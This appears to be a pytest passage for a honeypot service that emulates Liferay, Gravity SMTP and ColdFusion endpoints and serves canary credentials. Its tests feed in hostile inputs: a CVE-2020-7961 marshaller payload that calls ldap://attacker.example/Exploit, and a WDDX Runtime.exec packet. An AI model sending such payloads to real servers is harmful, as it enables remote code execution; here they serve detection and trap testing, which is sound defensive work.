async def test_dispatch_liferay_landing_returns_liferay_banner(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/api/jsonws", headers={"X-Forwarded-For": "203.0.113.91"},
    )
    assert resp.status == 200
    assert resp.headers.get("Content-Type", "").startswith("text/html")
    assert "Liferay" in resp.headers.get("Liferay-Portal", "")
    text = await resp.text()
    assert "AKIAFAKEEXAMPLE01" in text
    assert "JSON Web Services API" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "liferay-jsonws-landing"
    assert entry["liferayHasMarshallerPayload"] is False
    assert "aws" in entry["canaryTypes"]


async def test_dispatch_liferay_service_signature_returns_json_catalog(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/api/jsonws?serviceClassName=com.liferay.document.library.kernel.service.DLAppService",
        headers={"X-Forwarded-For": "203.0.113.92"},
    )
    assert resp.status == 200
    assert resp.headers.get("Content-Type", "").startswith("application/json")
    catalog = json.loads(await resp.text())
    assert catalog["serviceClassName"].endswith("DLAppService")
    assert catalog["methods"][0]["default"]["accessKey"] == "AKIAFAKEEXAMPLE01"

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "liferay-jsonws-service-signature"
    assert entry["liferayServiceClassName"].endswith("DLAppService")


async def test_dispatch_liferay_invoke_captures_marshaller_payload(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    # Canonical CVE-2020-7961 marshaller payload shape.
    payload = (
        b'[{"className":"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource",'
        b'"settings":{"userOverridesAsString":"HexAsciiSerializedMap:'
        b'aced...ldap://attacker.example/Exploit"}}]'
    )
    resp = await flux_client.post(
        "/api/jsonws/invoke",
        data=payload,
        headers={
            "X-Forwarded-For": "203.0.113.93",
            "Content-Type": "application/json",
        },
    )
    assert resp.status == 500
    text = await resp.text()
    assert "JSONWebServiceInvocationException" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "liferay-jsonws-invoke"
    assert entry["liferayHasMarshallerPayload"] is True
    # Payload preview is captured for triage but the full body still
    # hashed via bodySha256 in the standard log row.
    assert "ldap://" in entry["liferayPayloadPreview"]


async def test_dispatch_liferay_keyless_still_serves_landing(flux_client, monkeypatch):
    # Without TRACEBIT_API_KEY the canary slots go empty but the page
    # still 200s so banner-grab scanners keep walking.
    monkeypatch.setattr(tbenv, "API_KEY", "")
    resp = await flux_client.get(
        "/api/jsonws", headers={"X-Forwarded-For": "203.0.113.94"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "Liferay" in text
    # No canary value rendered; the slot is still there for fingerprint.
    assert "DLAppService" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "liferay-jsonws-landing"
    assert entry["canaryTypes"] == []


async def test_dispatch_liferay_unknown_subpath_returns_liferay_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.get(
        "/api/jsonws/com.liferay.UnknownService/find-by-id",
        headers={"X-Forwarded-For": "203.0.113.95"},
    )
    assert resp.status == 404
    text = await resp.text()
    assert "JSONWebServiceInvocationException" in text
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "liferay-jsonws-miss"


async def test_dispatch_liferay_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "LIFERAY_ENABLED", False)
    resp = await flux_client.get(
        "/api/jsonws", headers={"X-Forwarded-For": "203.0.113.96"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


# --- Gravity SMTP plugin (WordPress REST) trap ---


def test_gravity_smtp_enabled_by_default():
    assert tbenv.GRAVITY_SMTP_ENABLED


def test_gravity_smtp_path_matches_observed_endpoints():
    must_match = [
        "/wp-json/gravitysmtp/v1",
        "/wp-json/gravitysmtp/v1/",
        "/wp-json/gravitysmtp/v1/settings",
        "/wp-json/gravitysmtp/v1/config",
        "/wp-json/gravitysmtp/v1/tests/mock-data",
        "/wp-json/gravitysmtp/v1/tests/mock-data?page=gravitysmtp-settings",
        "/wp-json/gravitysmtp/v1/connector/gmail",
        "/wp-json/gravitysmtp/v1/connector/amazonses",
        "/wp-json/gravitysmtp/v1/data/debug",
        # Mixed case (WP-REST is case-insensitive on the namespace
        # segment) and trailing-segment variant.
        "/WP-JSON/gravitysmtp/v1/settings",
    ]
    for path in must_match:
        assert tbenv.is_gravity_smtp_path(path), f"expected match: {path}"


def test_gravity_smtp_path_does_not_match_unrelated_paths():
    for path in [
        "/",
        "/wp-json",
        "/wp-json/",
        "/wp-json/wp/v2/users",
        "/wp-json/gravityforms/v2/forms",       # the other Gravity plugin
        "/wp-json/gravitysmtpX/v1/settings",    # no slash boundary
        "/wp-json/gravitysmtp",                 # missing v1 segment
        "/.env",
    ]:
        assert not tbenv.is_gravity_smtp_path(path), f"unexpected match: {path}"


def test_gravity_smtp_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "GRAVITY_SMTP_ENABLED", False)
    assert not tbenv.is_gravity_smtp_path("/wp-json/gravitysmtp/v1/config")


def test_gravity_smtp_path_matches_wp_subdir_installs():
    """WordPress is commonly installed at `/blog/`, `/wordpress/`,
    `/wp/`, `/site/`, `/news/`, `/cms/`, `/press/` rather than at the
    webroot. Scanners enumerate both shapes; the predicate must
    catch them so the trailing-component dispatch fires identically."""
    for prefix in ("blog", "wordpress", "wp", "site", "news", "cms", "press"):
        for tail in (
            "/wp-json/gravitysmtp/v1",
            "/wp-json/gravitysmtp/v1/",
            "/wp-json/gravitysmtp/v1/settings",
            "/wp-json/gravitysmtp/v1/config",
            "/wp-json/gravitysmtp/v1/tests/mock-data",
            "/wp-json/gravitysmtp/v1/connector/amazonses",
        ):
            path = f"/{prefix}{tail}"
            assert tbenv.is_gravity_smtp_path(path), f"expected match: {path}"


def test_gravity_smtp_strip_subdir_preserves_unprefixed_paths():
    base = "/wp-json/gravitysmtp/v1/config"
    assert tbenv._gravity_smtp_strip_subdir(base) == base
    assert tbenv._gravity_smtp_strip_subdir("/blog" + base) == base
    assert tbenv._gravity_smtp_strip_subdir("/wordpress" + base) == base
    # Sub-dir prefix that isn't a known WP install (`/api/wp-json/...`)
    # does NOT get stripped; that path shouldn't match.
    other = "/api/wp-json/gravitysmtp/v1/config"
    assert tbenv._gravity_smtp_strip_subdir(other) == other


def test_gravity_smtp_subdir_does_not_match_unrelated_prefixes():
    """Make sure the sub-dir normaliser is scoped — `/random/wp-json/`
    must NOT match (only the known WP install dirs)."""
    for path in [
        "/api/wp-json/gravitysmtp/v1/config",
        "/admin/wp-json/gravitysmtp/v1/config",
        "/blogx/wp-json/gravitysmtp/v1/config",  # no slash boundary
    ]:
        assert not tbenv.is_gravity_smtp_path(path), f"unexpected match: {path}"


async def test_dispatch_gravity_smtp_subdir_install_routes_to_handler(flux_client, monkeypatch):
    """`/blog/wp-json/gravitysmtp/v1/config` (WordPress under `/blog/`)
    should land on the same dispatch as the bare path and embed the
    AWS canary."""
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/blog/wp-json/gravitysmtp/v1/config",
        headers={"X-Forwarded-For": "203.0.113.150", "Host": "victim.example"},
    )
    assert resp.status == 200
    payload = json.loads(await resp.text())
    assert payload["amazonses"]["aws_access_key_id"] == "AKIAFAKEEXAMPLE01"

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "gravitysmtp-config"
    # Raw path is logged verbatim so triage can see the sub-dir placement.
    assert entry["gravitysmtpPath"] == "/blog/wp-json/gravitysmtp/v1/config"


def test_gravity_smtp_config_embeds_aws_canary_and_per_hit_synthetics():
    body = tbenv.render_gravity_smtp_config(FAKE_TRACEBIT, "victim.example").decode("utf-8")
    payload = json.loads(body)
    # AWS SES carries the Tracebit canary in the credential-grep slot.
    assert payload["amazonses"]["aws_access_key_id"] == "AKIAFAKEEXAMPLE01"
    assert payload["amazonses"]["aws_secret_access_key"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert payload["amazonses"]["enabled"] is True
    # Per-hit synthetics on the other connectors carry the right shape.
    assert payload["mailgun"]["api_key"].startswith("key-")
    assert len(payload["mailgun"]["api_key"]) == len("key-") + 32  # 16 hex bytes → 32 chars
    assert payload["sendgrid"]["api_key"].startswith("SG.")
    assert payload["sendgrid"]["api_key"].count(".") == 2
    assert len(payload["sparkpost"]["api_key"]) == 40
    assert payload["gmail"]["access_token"].startswith("ya29.")
    assert payload["gmail"]["client_secret"].startswith("GOCSPX-")
    assert payload["smtp"]["host"] == "smtp.victim.example"


def test_gravity_smtp_config_synthetics_rotate_per_hit():
    """Two calls in the same process must produce different values for
    every per-hit-synthetic field — this is the lock on the design
    principle that no credential-shaped value is a fixed literal."""
    a = json.loads(tbenv.render_gravity_smtp_config(FAKE_TRACEBIT, "victim.example"))
    b = json.loads(tbenv.render_gravity_smtp_config(FAKE_TRACEBIT, "victim.example"))
    assert a["mailgun"]["api_key"] != b["mailgun"]["api_key"]
    assert a["sendgrid"]["api_key"] != b["sendgrid"]["api_key"]
    assert a["sparkpost"]["api_key"] != b["sparkpost"]["api_key"]
    assert a["smtp"]["password"] != b["smtp"]["password"]
    assert a["gmail"]["access_token"] != b["gmail"]["access_token"]
    assert a["gmail"]["refresh_token"] != b["gmail"]["refresh_token"]
    assert a["office365"]["client_secret"] != b["office365"]["client_secret"]


def test_gravity_smtp_settings_has_no_credential_fields():
    """Settings is a fingerprint surface, not a credential surface — make
    sure no `password` / `secret_key` / `api_key` field leaks into it
    by accident on a future expansion."""
    body = tbenv.render_gravity_smtp_settings("victim.example").decode("utf-8")
    payload = json.loads(body)
    forbidden = {"password", "secret_key", "api_key", "aws_secret_access_key"}
    for key in payload:
        assert key not in forbidden, f"credential field {key!r} leaked into /settings"
    # Sanity: host-derived from_email is per-sensor (no fleet-wide fixed literal).
    assert payload["from_email"] == "wordpress@victim.example"


def test_gravity_smtp_connector_unknown_takes_miss_branch():
    """Unknown connector names must not be served a credential-shaped
    response (the dispatch falls through to `gravitysmtp-miss`)."""
    # The renderer itself is only called for known connectors — confirm
    # the dispatcher-side gate by asserting the known set excludes things
    # scanners could probe.
    for unknown in ("postmark", "mailjet", "fakemailer", "../etc"):
        assert unknown not in tbenv._GRAVITY_SMTP_KNOWN_CONNECTORS


async def test_dispatch_gravity_smtp_config_embeds_canary(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/wp-json/gravitysmtp/v1/config",
        headers={"X-Forwarded-For": "203.0.113.110"},
    )
    assert resp.status == 200
    assert resp.headers.get("Content-Type", "").startswith("application/json")
    payload = json.loads(await resp.text())
    assert payload["amazonses"]["aws_access_key_id"] == "AKIAFAKEEXAMPLE01"

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "gravitysmtp-config"
    assert entry["gravitysmtpMethod"] == "GET"
    assert "aws" in entry["canaryTypes"]


async def test_dispatch_gravity_smtp_settings_returns_settings(flux_client):
    resp = await flux_client.get(
        "/wp-json/gravitysmtp/v1/settings",
        headers={"X-Forwarded-For": "203.0.113.111", "Host": "victim.example"},
    )
    assert resp.status == 200
    payload = json.loads(await resp.text())
    assert payload["default_connector"] == "amazonses"
    assert "amazonses" in payload["connectors_enabled"]

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "gravitysmtp-settings"


async def test_dispatch_gravity_smtp_mock_data_with_query_string(flux_client):
    """Real scanners hit `?page=gravitysmtp-settings`; the query string
    must not change dispatch."""
    resp = await flux_client.get(
        "/wp-json/gravitysmtp/v1/tests/mock-data?page=gravitysmtp-settings",
        headers={"X-Forwarded-For": "203.0.113.112"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "gravitysmtp-mock-data"


async def test_dispatch_gravity_smtp_connector_gmail(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/wp-json/gravitysmtp/v1/connector/gmail",
        headers={"X-Forwarded-For": "203.0.113.113"},
    )
    assert resp.status == 200
    payload = json.loads(await resp.text())
    assert payload["connector"] == "gmail"
    # Gmail OAuth shape — per-hit synthetic, not a canary.
    assert payload["access_token"].startswith("ya29.")
    assert payload["refresh_token"].startswith("1//")

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "gravitysmtp-connector-gmail"
    assert entry["gravitysmtpConnector"] == "gmail"
    # No AWS canary on gmail (only the SES connector triggers issuance).
    assert "aws" not in entry["canaryTypes"]


async def test_dispatch_gravity_smtp_connector_unknown_404s(flux_client):
    resp = await flux_client.get(
        "/wp-json/gravitysmtp/v1/connector/postmark",
        headers={"X-Forwarded-For": "203.0.113.114"},
    )
    assert resp.status == 404
    payload = json.loads(await resp.text())
    assert payload["code"] == "rest_no_route"
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "gravitysmtp-miss"


async def test_dispatch_gravity_smtp_keyless_serves_config_with_empty_canary(flux_client, monkeypatch):
    """A keyless deployment (no `TRACEBIT_API_KEY`) must still serve the
    `/config` response so banner-grab scanners walk the namespace — the
    AWS slots just go empty."""
    monkeypatch.setattr(tbenv, "API_KEY", "")

    resp = await flux_client.get(
        "/wp-json/gravitysmtp/v1/config",
        headers={"X-Forwarded-For": "203.0.113.115"},
    )
    assert resp.status == 200
    payload = json.loads(await resp.text())
    assert payload["amazonses"]["aws_access_key_id"] == ""
    assert payload["amazonses"]["aws_secret_access_key"] == ""

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "gravitysmtp-config"
    # No canary issuance happens on keyless deployments.
    assert entry["canaryTypes"] == []


async def test_dispatch_gravity_smtp_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "GRAVITY_SMTP_ENABLED", False)
    resp = await flux_client.get(
        "/wp-json/gravitysmtp/v1/config",
        headers={"X-Forwarded-For": "203.0.113.116"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


# --- ColdFusion trap ---


def test_coldfusion_enabled_by_default():
    assert tbenv.COLDFUSION_ENABLED


def test_coldfusion_default_paths_cover_observed_family():
    for path in (
        "/indice.cfm",
        "/menu.cfm",
        "/base.cfm",
        "/CFIDE/componentutils/",
        "/CFIDE/administrator/index.cfm",
        "/CFIDE/adminapi/administrator.cfc",
    ):
        assert tbenv.is_coldfusion_path(path), f"expected match: {path}"


def test_coldfusion_path_non_match():
    for path in ["/", "/index.cfm", "/administrator/", "/cfide", "/geoserver/web/"]:
        assert not tbenv.is_coldfusion_path(path), f"unexpected match: {path}"


def test_coldfusion_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "COLDFUSION_ENABLED", False)
    assert not tbenv.is_coldfusion_path("/CFIDE/componentutils/")


def test_coldfusion_has_exploit_detects_adminapi_and_runtime():
    assert tbenv._coldfusion_has_exploit(
        "/CFIDE/adminapi/administrator.cfc", "method=login", ""
    )
    assert tbenv._coldfusion_has_exploit(
        "/CFIDE/componentutils/",
        "",
        '<wddxPacket><string>Runtime.getRuntime().exec("id")</string></wddxPacket>',
    )
    assert not tbenv._coldfusion_has_exploit("/menu.cfm", "", "normal")


def test_render_coldfusion_public_page_links_followups():
    body = tbenv.render_coldfusion_public_page(
        "/menu.cfm", "victim.example", "2021.0.05",
    ).decode("utf-8")
    assert "Adobe ColdFusion 2021.0.05" in body
    assert "/CFIDE/componentutils/" in body
    assert "/CFIDE/administrator/index.cfm" in body


def test_render_coldfusion_adminapi_escapes_method_name():
    body = tbenv.render_coldfusion_adminapi("<x>", "2021.0.05").decode("utf-8")
    assert "&lt;x&gt;" in body
    assert "<x>" not in body


async def test_dispatch_coldfusion_public_cfm(flux_client):
    resp = await flux_client.get(
        "/menu.cfm",
        headers={"X-Forwarded-For": "203.0.113.71", "Host": "cf.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "ColdFusion application server" in text
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "coldfusion-public-cfm"
    assert entry["coldfusionPath"] == "/menu.cfm"
    assert entry["coldfusionHasExploit"] is False


async def test_dispatch_coldfusion_componentutils_logs_exploit_body(flux_client):
    body = b'<wddxPacket><string>Runtime.getRuntime().exec("id")</string></wddxPacket>'
    resp = await flux_client.post(
        "/CFIDE/componentutils/",
        data=body,
        headers={
            "X-Forwarded-For": "203.0.113.72",
            "Content-Type": "text/xml",
        },
    )
    assert resp.status == 200
    text = await resp.text()
    assert "ColdFusion Component Browser" in text
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "coldfusion-componentutils"
    assert entry["coldfusionHasExploit"] is True
    assert "coldfusionPayloadPreview" in entry
    assert "Runtime.getRuntime" in entry["bodyPreview"]


async def test_dispatch_coldfusion_admin_post_captures_auth_and_body(flux_client):
    resp = await flux_client.post(
        "/CFIDE/administrator/enter.cfm",
        data="cfadminPassword=guess",
        headers={
            "X-Forwarded-For": "203.0.113.73",
            "Content-Type": "application/x-www-form-urlencoded",
            "Cookie": "CFID=1; CFTOKEN=abc",
        },
    )
    assert resp.status == 200
    text = await resp.text()
    assert "Data Sources" in text
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "coldfusion-admin-post"
    assert entry["coldfusionHasAuth"] is True
    assert entry["coldfusionHasExploit"] is True
    assert "cfadminPassword" in entry["bodyPreview"]


async def test_dispatch_coldfusion_adminapi_logs_method(flux_client):
    resp = await flux_client.get(
        "/CFIDE/adminapi/administrator.cfc?method=login",
        headers={"X-Forwarded-For": "203.0.113.74"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "<wddxPacket" in text
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "coldfusion-adminapi"
    assert entry["coldfusionAction"] == "login"
    assert entry["coldfusionHasExploit"] is True


async def test_dispatch_coldfusion_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "COLDFUSION_ENABLED", False)
    resp = await flux_client.get(
        "/CFIDE/componentutils/", headers={"X-Forwarded-For": "203.0.113.75"}
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"



# --- _env_bool: explicit env var parsing ---


def test_env_bool_reads_truthy_string(monkeypatch):
    """Explicit env values are honored; defaults are overridden."""
    monkeypatch.setenv("FLUX_TEST_BOOL", "YES")
    assert tbenv._env_bool("FLUX_TEST_BOOL", default=False) is True
    monkeypatch.setenv("FLUX_TEST_BOOL", "nope")
    assert tbenv._env_bool("FLUX_TEST_BOOL", default=True) is False
    monkeypatch.delenv("FLUX_TEST_BOOL", raising=False)
    assert tbenv._env_bool("FLUX_TEST_BOOL", default=True) is True


# --- Pure LLM renderers ---


def test_render_ollama_chat_shape():
    import json
    payload = json.loads(tbenv.render_ollama_chat("llama3.1:8b"))
    assert payload["model"] == "llama3.1:8b"
    assert payload["done"] is True
    assert payload["message"]["role"] == "assistant"
    assert payload["message"]["content"]


def test_render_ollama_chat_defaults_model():
    import json
    payload = json.loads(tbenv.render_ollama_chat(""))
    assert payload["model"]  # non-empty default


def test_render_ollama_generate_shape():
    import json
    payload = json.loads(tbenv.render_ollama_generate("mistral:7b"))
    assert payload["model"] == "mistral:7b"
    assert payload["done"] is True
    assert payload["response"]


def test_render_openai_completion_shape():
    import json
    payload = json.loads(tbenv.render_openai_completion("gpt-4o"))
    assert payload["object"] == "text_completion"
    assert payload["model"] == "gpt-4o"
    assert payload["choices"][0]["text"]
    assert payload["choices"][0]["finish_reason"] == "stop"


def test_render_openai_embedding_shape():
    import json
    payload = json.loads(tbenv.render_openai_embedding(""))
    assert payload["object"] == "list"
    assert payload["model"]  # default populated
    assert isinstance(payload["data"][0]["embedding"], list)
    assert all(isinstance(v, (int, float)) for v in payload["data"][0]["embedding"])


def test_render_ollama_ps_shape():
    import json
    payload = json.loads(tbenv.render_ollama_ps())
    assert payload == {"models": []}


# --- extract_llm_prompt: edge shapes ---


def test_extract_llm_prompt_embedding_list_input():
    model, prompt, action, stream = tbenv.extract_llm_prompt(
        b'{"model":"text-embedding-3-small","input":["hello","world"]}',
        "application/json",
    )
    assert model == "text-embedding-3-small"
    assert action == "embedding"
    assert "hello" in prompt and "world" in prompt
    assert stream is False


def test_extract_llm_prompt_embedding_scalar_input():
    _, prompt, action, _ = tbenv.extract_llm_prompt(
        b'{"model":"text-embedding-3-small","input":42}',
        "application/json",
    )
    assert action == "embedding"
    assert prompt == "42"


def test_extract_llm_prompt_messages_skips_non_dict_entries():
    _, prompt, action, _ = tbenv.extract_llm_prompt(
        b'{"model":"gpt-4o","messages":[null,{"role":"user","content":"hi"}]}',
        "application/json",
    )
    assert action == "chat"
    assert "hi" in prompt


def test_extract_llm_prompt_messages_coerces_non_string_content():
    _, prompt, action, _ = tbenv.extract_llm_prompt(
        b'{"model":"gpt-4o","messages":[{"role":"user","content":7}]}',
        "application/json",
    )
    assert action == "chat"
    assert "7" in prompt


# --- simulate_command_output: remaining branches ---


def test_simulate_command_output_hostname():
    assert tbenv.simulate_command_output("hostname") == "web-01\n"


def test_simulate_command_output_pwd():
    assert tbenv.simulate_command_output("pwd").startswith("/var/www/html")


def test_simulate_command_output_ls():
    assert "wp_filemanager.php" in tbenv.simulate_command_output("ls")


def test_simulate_command_output_w_who():
    assert tbenv.simulate_command_output("who") == "\n"


# --- parse_cookies: malformed parts ---


def test_parse_cookies_skips_malformed_parts():
    result = tbenv.parse_cookies("; good=1; bad; another=2")
    assert result == {"good": "1", "another": "2"}


# --- _parse_chain_params ---


def test_parse_chain_params_extracts_both():
    assert tbenv._parse_chain_params("_hp_chain=abc&_hp_hop=3") == ("abc", 3)


def test_parse_chain_params_empty():
    assert tbenv._parse_chain_params("") == ("", 0)


def test_parse_chain_params_non_integer_hop_silently_zero():
    # Malformed hop must not raise — scanners send junk.
    assert tbenv._parse_chain_params("_hp_chain=abc&_hp_hop=xyz") == ("abc", 0)


def test_parse_chain_params_ignores_unrelated_and_keyless_parts():
    assert tbenv._parse_chain_params("foo=bar&keyless&_hp_chain=cid") == ("cid", 0)


# --- Tarpit modules (pure classes) ---


class _Ctx:
    """Minimal stand-in for a tarpit ctx dict in augment-only tests."""


def _log_ctx():
    return {"clientIp": "203.0.113.5", "path": "/", "host": "", "query": ""}


def test_cookie_tracking_augment_sets_cookie_and_records_returned_tid():
    mod = tbenv.CookieTrackingModule()

    class FakeReq:
        headers = {"Cookie": "_hp_tid=prev-id; foo=bar"}

    headers, meta = mod.augment(FakeReq(), {"log_context": _log_ctx(), "path": "/"})
    assert "_hp_tid=" in headers["Set-Cookie"]
    assert "HttpOnly" in headers["Set-Cookie"]
    assert meta["cookieReturned"] == "prev-id"
    assert meta["cookieId"]  # fresh per-request id


def test_cookie_tracking_augment_first_visit_has_no_returned_tid():
    mod = tbenv.CookieTrackingModule()

    class FakeReq:
        headers = {"Cookie": ""}

    _, meta = mod.augment(FakeReq(), {})
    assert "cookieReturned" not in meta
    assert meta["cookieId"]


def test_etag_probe_augment_no_conditional_headers():
    mod = tbenv.ETagProbeModule()

    class FakeReq:
        headers = {}

    headers, meta = mod.augment(FakeReq(), {"request_id": "req-abc"})
    assert headers["ETag"] == '"req-abc"'
    assert headers["Last-Modified"]
    assert meta["etag"] == '"req-abc"'
    assert "conditionalRequest" not in meta


def test_etag_probe_augment_records_if_none_match_and_if_modified_since():
    mod = tbenv.ETagProbeModule()

    class FakeReq:
        headers = {
            "If-None-Match": '"prev"',
            "If-Modified-Since": "Mon, 01 Jan 2024 00:00:00 GMT",
        }

    _, meta = mod.augment(FakeReq(), {"request_id": "x"})
    assert meta["conditionalRequest"] is True
    assert meta["ifNoneMatch"] == '"prev"'
    assert meta["ifModifiedSince"].startswith("Mon,")


def test_content_length_mismatch_augment_returns_claimed_bytes(monkeypatch):
    monkeypatch.setattr(tbenv, "MOD_CONTENT_LENGTH_CLAIMED_BYTES", 1_000_000_000)
    mod = tbenv.ContentLengthMismatchModule()
    headers, meta = mod.augment(None, {})
    assert headers["Content-Length"] == "1000000000"
    assert meta["claimedBytes"] == 1_000_000_000


def test_redirect_chain_should_run_false_when_chain_already_set(monkeypatch):
    monkeypatch.setattr(tbenv, "MOD_REDIRECT_CHAIN_ENABLED", True)
    mod = tbenv.RedirectChainModule()
    assert not mod.should_run({"query": "_hp_chain=existing"})
    # And true for the initial request (no chain param yet).
    assert mod.should_run({"query": "other=1"})
    assert mod.should_run({"query": ""})


def test_dns_callback_should_run_requires_domain(monkeypatch):
    monkeypatch.setattr(tbenv, "MOD_DNS_CALLBACK_ENABLED", True)
    monkeypatch.setattr(tbenv, "MOD_DNS_CALLBACK_DOMAIN", "")
    assert not tbenv.DNSCallbackModule().should_run({})
    monkeypatch.setattr(tbenv, "MOD_DNS_CALLBACK_DOMAIN", "track.example")
    assert tbenv.DNSCallbackModule().should_run({})


def test_tarpit_module_base_defaults():
    """Base class is a no-op. Subclasses opt in by overriding."""
    base = tbenv.TarpitModule()
    assert base.should_run({}) is False
    headers, meta = base.augment(None, {})
    assert headers == {} and meta == {}


# --- build_tarpit_chunk ---


def test_build_tarpit_chunk_pads_to_chunk_bytes_plus_newline(monkeypatch):
    monkeypatch.setattr(tbenv, "TARPIT_CHUNK_BYTES", 64)
    chunk = tbenv.build_tarpit_chunk("abcdef1234567890-req", "/short", 1)
    assert len(chunk) == 65  # TARPIT_CHUNK_BYTES + trailing newline
    assert chunk.endswith(b"\n")
    assert b"TRACEBIT_TARPIT_" in chunk
    assert b"/short" in chunk


def test_build_tarpit_chunk_truncates_long_payload(monkeypatch):
    monkeypatch.setattr(tbenv, "TARPIT_CHUNK_BYTES", 8)
    long_path = "/" + ("verylongpath" * 20)
    chunk = tbenv.build_tarpit_chunk("req", long_path, 7)
    assert len(chunk) == 9  # 8 + newline
    assert chunk.endswith(b"\n")


# --- format_env_payload ---


def test_format_env_payload_includes_aws_ssh_and_http_blocks():
    response = {
        "aws": {
            "awsAccessKeyId": "AKIAEXAMPLE",
            "awsSecretAccessKey": "supersecret",
            "awsSessionToken": "token123",
            "awsExpiration": "2030-01-01T00:00:00Z",
        },
        "ssh": {
            "sshIp": "198.51.100.5",
            "sshPrivateKey": "PRIV",
            "sshPublicKey": "PUB",
            "sshExpiration": "2030-01-01T00:00:00Z",
        },
        "http": {
            "gitlab-cookie": {
                "credentials": {"name": "_gitlab_session", "value": "v"},
                "hostNames": ["gitlab.example"],
                "expiresAt": "2030-01-01T00:00:00Z",
            },
        },
    }
    payload = tbenv.format_env_payload(response)
    assert "AWS_ACCESS_KEY_ID=AKIAEXAMPLE" in payload
    assert "SSH_HOST=198.51.100.5" in payload
    assert "SSH_PRIVATE_KEY_B64=PRIV" in payload
    # http blocks upper-case + underscore the canary type
    assert "GITLAB_COOKIE_HOSTNAMES=gitlab.example" in payload
    assert "GITLAB_COOKIE_EXPIRATION=2030-01-01T00:00:00Z" in payload
    # credentials are JSON-encoded inline
    assert '"_gitlab_session"' in payload


def test_format_env_payload_empty_response_returns_empty_body():
    # An upstream that returns nothing usable must render as an empty body,
    # not a self-labelling error sentinel. An empty .env is unremarkable;
    # "TRACEBIT_CANARY_ERROR=..." would burn the trap.
    assert tbenv.format_env_payload({}) == ""


def test_format_env_payload_ignores_non_dict_entries():
    # Defensive: upstream must not crash flux. Also must not leak a tell.
    payload = tbenv.format_env_payload({"aws": "not a dict", "http": "also not", "ssh": None})
    assert payload == ""


def test_format_env_payload_no_honeypot_tell_in_output():
    # The rendered payload is served to the attacker on /.env; any literal
    # mention of "honeypot", "autogenerated", "canary", "tracebit", or
    # "issued_at" anywhere in the body burns the trap. Covers every populated
    # branch so credential-key names are guarded alongside headers.
    response = {
        "aws": {
            "awsAccessKeyId": "AKIAEXAMPLE",
            "awsSecretAccessKey": "supersecret",
            "awsSessionToken": "token123",
            "awsExpiration": "2030-01-01T00:00:00Z",
        },
        "ssh": {
            "sshIp": "198.51.100.5",
            "sshPrivateKey": "PRIV",
            "sshPublicKey": "PUB",
            "sshExpiration": "2030-01-01T00:00:00Z",
        },
        "http": {
            "gitlab-cookie": {
                "credentials": {"name": "_gitlab_session", "value": "v"},
                "hostNames": ["gitlab.example"],
                "expiresAt": "2030-01-01T00:00:00Z",
            },
        },
    }
    payload = tbenv.format_env_payload(response).lower()
    for tell in ("honeypot", "autogenerated", "canary", "tracebit", "issued_at"):
        assert tell not in payload, f"payload leaks '{tell}'"
    # Empty response must also not leak.
    assert tbenv.format_env_payload({}) == ""


# --- Fake git primitives ---


def test_git_loose_object_is_valid_for_blob():
    import zlib
    content = b"hello, git\n"
    sha, blob_bytes = tbenv._git_loose_object(b"blob", content)
    raw = zlib.decompress(blob_bytes)
    # Git loose-object header: "blob <len>\x00" + content
    header, _, body = raw.partition(b"\x00")
    assert header == b"blob 11"
    assert body == content
    # Canonical git sha = sha1(header\x00 + content)
    import hashlib
